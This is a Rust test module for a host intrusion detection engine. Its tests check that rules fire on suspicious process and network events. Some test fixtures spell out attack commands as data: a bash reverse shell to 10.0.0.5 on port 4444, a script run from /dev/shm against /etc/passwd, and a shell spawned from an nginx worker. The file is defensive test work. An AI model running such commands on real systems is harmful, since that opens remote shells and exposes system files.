pub mod alerts;
pub mod correlation;
pub mod rules;

pub use alerts::{Alert, SecurityEvent, Severity};
pub use correlation::DetectionEngine;

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::{Duration, Utc};
    use serde_json::json;

    #[test]
    fn detects_temp_binary_and_script_execution() {
        let mut engine = DetectionEngine::new(5, 10);

        let binary_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: Utc::now(),
            pid: 501,
            ppid: 1,
            uid: 1000,
            name: "dropper".into(),
            exe: Some("/tmp/dropper".into()),
            cmdline: "/tmp/dropper --quiet".into(),
        });
        assert_eq!(binary_alerts.len(), 1);
        assert_eq!(binary_alerts[0].rule_id, "AEGIS-001");
        assert_eq!(binary_alerts[0].severity, Severity::High);

        let script_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: Utc::now(),
            pid: 502,
            ppid: 1,
            uid: 1000,
            name: "python3".into(),
            exe: Some("/usr/bin/python3".into()),
            cmdline: "python3 /dev/shm/stage2.py /etc/passwd".into(),
        });
        assert_eq!(script_alerts.len(), 1);
        assert_eq!(script_alerts[0].rule_id, "AEGIS-001");
    }

    #[test]
    fn deserializes_ebpf_payload_without_timestamp() {
        let mut engine = DetectionEngine::new(5, 10);
        let raw = json!({
            "event_type": "process_started",
            "source": "ebpf_kernel",
            "pid": 348366,
            "ppid": 280047,
            "uid": 1000,
            "name": "aegis-kernel-te",
            "exe": "/tmp/aegis-kernel-test",
            "cmdline": "/tmp/aegis-kernel-test hello from kernel"
        });
        let event: SecurityEvent = serde_json::from_value(raw).unwrap();
        let alerts = engine.process_event(event);
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].rule_id, "AEGIS-001");
    }

    #[test]
    fn ignores_benign_file_ops_in_temp() {
        let mut engine = DetectionEngine::new(5, 10);

        let cp_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: Utc::now(),
            pid: 503,
            ppid: 1,
            uid: 1000,
            name: "cp".into(),
            exe: Some("/usr/bin/gnucp".into()),
            cmdline: "cp /usr/bin/echo /tmp/aegis-kernel-test (/usr/bin/gnucp)".into(),
        });
        assert!(cp_alerts.is_empty());

        let script_arg_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: Utc::now(),
            pid: 504,
            ppid: 1,
            uid: 1000,
            name: "python3".into(),
            exe: Some("/usr/bin/python3".into()),
            cmdline: "python3 /opt/tools/cleanup.py /tmp/old.log".into(),
        });
        assert!(script_arg_alerts.is_empty());
    }

    #[test]
    fn detects_reverse_shell() {
        let mut engine = DetectionEngine::new(5, 10);
        let alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: Utc::now(),
            pid: 999,
            ppid: 1,
            uid: 1000,
            name: "bash".into(),
            exe: Some("/usr/bin/bash".into()),
            cmdline: "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1".into(),
        });
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].rule_id, "AEGIS-002");
        assert_eq!(alerts[0].severity, Severity::Critical);
    }

    #[test]
    fn correlates_outbound_burst() {
        let mut engine = DetectionEngine::new(3, 10);
        let base = Utc::now();
        for i in 0..2 {
            let res = engine.process_event(SecurityEvent::NetworkConnectionOpened {
                timestamp: base + Duration::seconds(i),
                local_addr: "10.0.0.2:40000".into(),
                remote_addr: format!("198.51.100.{}:443", i + 1),
                state: "ESTABLISHED".into(),
                uid: 1000,
            });
            assert!(res.is_empty());
        }
        let alerts = engine.process_event(SecurityEvent::NetworkConnectionOpened {
            timestamp: base + Duration::seconds(2),
            local_addr: "10.0.0.2:40002".into(),
            remote_addr: "198.51.100.3:443".into(),
            state: "ESTABLISHED".into(),
            uid: 1000,
        });
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].rule_id, "AEGIS-003");
        assert_eq!(alerts[0].evidence.len(), 3);
    }

    #[test]
    fn detects_service_spawning_shell_with_parent_evidence() {
        let mut engine = DetectionEngine::new(5, 10);
        let base = Utc::now();

        let parent_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: base,
            pid: 8100,
            ppid: 1,
            uid: 33,
            name: "nginx".into(),
            exe: Some("/usr/sbin/nginx".into()),
            cmdline: "nginx: worker process".into(),
        });
        assert!(parent_alerts.is_empty());

        let child_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: base + Duration::seconds(1),
            pid: 8101,
            ppid: 8100,
            uid: 33,
            name: "sh".into(),
            exe: Some("/usr/bin/dash".into()),
            cmdline: "sh -c id; uname -a".into(),
        });
        assert_eq!(child_alerts.len(), 1);
        assert_eq!(child_alerts[0].rule_id, "AEGIS-004");
        assert_eq!(child_alerts[0].severity, Severity::Critical);
        assert_eq!(child_alerts[0].evidence.len(), 2);
        assert!(child_alerts[0].description.contains("nginx"));
    }

    #[test]
    fn ignores_normal_service_worker_children() {
        let mut engine = DetectionEngine::new(5, 10);
        let base = Utc::now();

        engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: base,
            pid: 8200,
            ppid: 1,
            uid: 0,
            name: "nginx".into(),
            exe: Some("/usr/sbin/nginx".into()),
            cmdline: "nginx: master process /usr/sbin/nginx".into(),
        });

        let worker_alerts = engine.process_event(SecurityEvent::ProcessStarted {
            timestamp: base + Duration::seconds(1),
            pid: 8201,
            ppid: 8200,
            uid: 33,
            name: "nginx".into(),
            exe: Some("/usr/sbin/nginx".into()),
            cmdline: "nginx: worker process".into(),
        });
        assert!(worker_alerts.is_empty());
    }
}
